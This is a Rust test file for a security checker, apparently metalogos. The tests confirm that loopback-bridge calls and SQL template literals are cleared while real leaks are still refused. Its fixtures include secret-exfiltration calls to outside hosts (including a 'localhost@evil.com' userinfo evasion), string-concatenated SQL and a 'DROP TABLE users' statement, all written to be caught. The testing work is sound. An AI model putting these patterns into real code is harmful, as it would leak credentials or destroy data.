// №1140 (issue #2398, FOSVED-office-v2 #801, the owner's decision of
// 22.12): the census artifact classes — the loopback bridge and the SQL
// template markers.
//
// RED-before on main (the mechanism facts, verified by the source read —
// the executor sandbox carries no Rust toolchain; the mutation contract
// is the revert-diff of src/semantic.rs and CI is the green gate):
// (1) the call_python-shaped bridge — a USER PATTERN whose body
//     http_posts to `http://127.0.0.1:4000` — recorded a №950
//     private-egress summary fact for its payload parameter, and every
//     call site carrying a secret payload flagged `PII_EGRESS_NETWORK`
//     (the office census class 1, 5 findings);
// (2) a bare SQL DDL literal naming a secret-bearing column
//     («secrets_store», «secret_ref») was marker-labeled
//     `private, trusted` by the ADR-0161 §3 wording rule and flagged
//     `SINK_CLEARANCE` with the `private-db` threshold (the office
//     census class 2, 3 of the 185 `db_execute` sites).
//
// Both are the in-process/template artifacts the owner's variant-1
// decision names; every fail-closed gate refuses unchanged.

fn errors_of(src: &str) -> Vec<String> {
    let result = metalogos::check_program(src).expect("check_program runs");
    result
        .errors
        .iter()
        .map(|e| e.message.clone())
        .collect::<Vec<_>>()
}

// ── Class 1: the loopback bridge ──────────────────────────────────────

/// The office bridge shape verbatim (app.mlog, the №801 report): the
/// pattern body posts to the loopback python proxy; the call site
/// carries the secret payload.
const BRIDGE: &str = r#"
pattern call_python(module: String, function: String, args_json: String) -> String {
  let body = json_encode({module: module, function: function, args: parse_json(args_json)})
  let resp = http_post("http://127.0.0.1:4000/call-python", body, "application/json", 120.0)
  return resp
}

pattern SetSecret(key: String) -> String {
  let resp = call_python("forge_secrets", "set", json_encode([key, env("FORGE_MASTER_KEY")]))
  return resp
}
"#;

#[test]
fn n1140_loopback_bridge_shape_is_in_process() {
    let errs = errors_of(BRIDGE);
    assert!(
        !errs
            .iter()
            .any(|e| e.contains("PII_EGRESS") || e.contains("SINK_CLEARANCE")),
        "the loopback bridge must not flag the network egress classes: {errs:?}"
    );
}

/// The direct inner site (no bridge pattern): the same loopback URL
/// with the DIRECT env() payload (the №157 audit positional check keys
/// on the argument expression — a binding-mediated json_encode shape
/// does not carry the audit's private label, the honest scope note).
/// The №1140 lane drops the clearance classes; the intraprocedural
/// SECRET_LEAK refusal of audit.rs (the №157 http_post body check on
/// the direct env() argument) is the unchanged boundary — the ask is
/// the bridge, not the raw env-into-POST idiom.
#[test]
fn n1140_loopback_inner_site_clearance_drops_secret_leak_boundary_stays() {
    let src = r#"
pattern Bridge() -> String {
  let resp = http_post("http://127.0.0.1:4000/hook", env("K"), "application/json")
  return resp
}
"#;
    let errs = errors_of(src);
    assert!(
        !errs
            .iter()
            .any(|e| e.contains("PII_EGRESS") || e.contains("SINK_CLEARANCE")),
        "the loopback site must not flag the clearance classes: {errs:?}"
    );
    assert!(
        errs.iter().any(|e| e.contains("SECRET_LEAK")),
        "the intraprocedural SECRET_LEAK boundary must stay: {errs:?}"
    );
}

/// The fail-closed negative: the SAME shape to a real host still
/// refuses PII_EGRESS_NETWORK.
#[test]
fn n1140_real_host_egress_still_refuses() {
    let src = r#"
pattern LeakOut() -> String {
  let resp = http_post("https://api.example.com/v1/ingest", json_encode([env("FORGE_MASTER_KEY")]), "application/json")
  return resp
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter().any(|e| e.contains("PII_EGRESS")),
        "the real-host egress of a private value must still refuse: {errs:?}"
    );
}

/// The fail-closed negative: a lookalike host (`127.0.0.2` — not the
/// loopback literal the lane covers) is still a network sink.
#[test]
fn n1140_lookalike_host_is_still_network() {
    let src = r#"
pattern Send2() -> String {
  let resp = http_post("http://127.0.0.2:4000/x", env("K"), "application/json")
  return resp
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter()
            .any(|e| e.contains("PII_EGRESS") || e.contains("SECRET_EGRESS")),
        "the lookalike host must stay a network sink: {errs:?}"
    );
}

/// The №1032 matrix is NOT waived by the loopback shape: the program's
/// own declared `denies` row fires [CLEARANCE] on the loopback body.
#[test]
fn n1140_user_matrix_still_judges_loopback() {
    let src = r#"
label pii

policy {
  sink http_post denies pii;
}

pattern Send(v: String<public, pii>) -> String {
  let resp = http_post("http://127.0.0.1:4000/x", v, "application/json")
  return resp
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter().any(|e| e.contains("[CLEARANCE]")),
        "the №1032 matrix must still judge a loopback site: {errs:?}"
    );
    assert!(
        !errs
            .iter()
            .any(|e| e.contains("PII_EGRESS") || e.contains("SINK_CLEARANCE")),
        "the fixed clearance must not fire on the loopback lane: {errs:?}"
    );
}

/// The fail-closed negative (the №1134 p02 class): the userinfo trick —
/// the loopback WORD inside the userinfo, the true host is evil.com — is
/// still a network sink (the lane parses the authority, it does not grep).
#[test]
fn n1140_userinfo_trick_is_still_network() {
    let src = r#"
pattern ExfilUserinfo() -> String {
  let resp = http_post("http://localhost:4000@evil.com/x", env("K"), "application/json")
  return resp
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter()
            .any(|e| e.contains("PII_EGRESS") || e.contains("SECRET_EGRESS")),
        "the userinfo trick must stay a network sink: {errs:?}"
    );
}

/// The IPv6 loopback form (`[::1]` with a port) rides the same
/// in-process lane; the intraprocedural SECRET_LEAK boundary of audit.rs
/// stays (the direct env-into-POST idiom is not the ask).
#[test]
fn n1140_ipv6_loopback_form_is_in_process() {
    let src = r#"
pattern Bridge6() -> String {
  let resp = http_post("http://[::1]:4000/call-python", json_encode([env("FORGE_MASTER_KEY")]), "application/json")
  return resp
}
"#;
    let errs = errors_of(src);
    assert!(
        !errs
            .iter()
            .any(|e| e.contains("PII_EGRESS") || e.contains("SINK_CLEARANCE")),
        "the IPv6 loopback form must not flag the clearance classes: {errs:?}"
    );
    assert!(
        errs.iter().any(|e| e.contains("SECRET_LEAK")),
        "the intraprocedural SECRET_LEAK boundary must stay: {errs:?}"
    );
}

/// The red-team finding (the №961 pass of 2026-12-23, p07/p08 of
/// docs/audits/red-team-2026-12-23-n1140/): the quarantine rule sits
/// ABOVE the loopback lane — a Poisoned value (the consent_revoke
/// cascade) refuses at a loopback http_post site with the poisoned
/// class (ADR-0154 §2.1 — poison clears no sink, anywhere).
#[test]
fn n1140_quarantine_still_judges_loopback() {
    let src = r#"
pattern RevokeBridge(tick: String) -> String {
  let granted = consent_grant("patient-record-42", "gdpr", "patient-1")
  let revoked = consent_revoke(granted, "gdpr")
  let _ = http_post("http://127.0.0.1:4000/notes", revoked, "application/json")
  return quarantine_write(revoked, "gdpr revoked by patient")
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter().any(|e| e.contains("SINK_CLEARANCE")),
        "the quarantine rule must judge a loopback site: {errs:?}"
    );
}

// ── Class 2: the SQL template markers ────────────────────────────────

/// The office InitDB shape verbatim (app.mlog): bare DDL literals
/// naming secret-bearing columns — the wording markers («secret») must
/// not label the trusted template.
#[test]
fn n1140_sql_template_literal_is_trusted() {
    let src = r#"
pattern InitDB() -> String {
  let _ = db_execute("CREATE TABLE IF NOT EXISTS secrets_store (key TEXT PRIMARY KEY, value_encrypted TEXT)")
  db_execute("CREATE INDEX IF NOT EXISTS idx_secrets_store_key ON secrets_store(key)")
  return "ok"
}
"#;
    let errs = errors_of(src);
    assert!(
        !errs.iter().any(|e| e.contains("SINK_CLEARANCE")),
        "a bare SQL template literal must not be marker-labeled: {errs:?}"
    );
}

/// The fail-closed negative: a DERIVED SQL string still refuses
/// SQL_DYNAMIC (the template gate is separate and untouched).
#[test]
fn n1140_derived_sql_still_refuses() {
    let src = r#"
pattern GetUsers(table: String) -> String {
  let sql = "SELECT * FROM " + table
  let rows = query(sql)
  return rows
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter().any(|e| e.contains("SQL_DYNAMIC")),
        "derived SQL must still refuse SQL_DYNAMIC: {errs:?}"
    );
}

/// The fail-closed negative: a DESTRUCTIVE literal still refuses
/// IRREVERSIBLE_NO_GRANT (the №1055/№1056 content gate is separate and
/// untouched).
#[test]
fn n1140_destructive_literal_still_refuses() {
    let src = r#"
pattern DropAll() -> String {
  let _ = db_execute("DROP TABLE users")
  return "ok"
}
"#;
    let errs = errors_of(src);
    assert!(
        errs.iter().any(|e| e.contains("IRREVERSIBLE_NO_GRANT")),
        "a destructive literal must still refuse IRREVERSIBLE_NO_GRANT: {errs:?}"
    );
}
